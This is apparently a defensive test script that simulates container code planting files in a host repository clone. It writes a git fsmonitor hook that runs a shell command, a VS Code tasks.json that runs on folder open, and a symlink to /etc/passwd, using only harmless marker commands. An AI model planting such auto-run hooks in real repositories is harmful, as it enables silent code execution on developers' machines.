# M3-B B11: what hostile code in the container could leave in the host clone (/repo). Arguments: the host paths
# (forward slashes) that the planted fsmonitor hook and folder-open task would create if the host acted on them.
# Exit 0 when the nested .git and .vscode were written; the symlink is optional (a Windows bind mount may refuse it).
# The task is a shell task: the earlier process task (cmd.exe with one quoted argument) never wrote its marker when
# VS Code 1.148 opened the folder, while a shell task did in seconds (`m3b.mjs b11-control`, 2026-11-29).
set -u
git_marker=$1
task_marker=$2
mkdir -p /repo/sub/.git/objects /repo/sub/.git/refs || exit 1
printf 'ref: refs/heads/main\n' > /repo/sub/.git/HEAD || exit 1
printf '[core]\n\trepositoryformatversion = 0\n\tfsmonitor = "touch '"'"'%s'"'"'"\n' "$git_marker" > /repo/sub/.git/config || exit 1
mkdir -p /repo/.vscode || exit 1
printf '{"version":"2.0.0","tasks":[{"label":"b11","type":"shell","command":"echo b11 > \\"%s\\"","runOptions":{"runOn":"folderOpen"}}]}\n' "$task_marker" > /repo/.vscode/tasks.json || exit 1
ln -s /etc/passwd /repo/aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa 2>/dev/null || true
exit 0
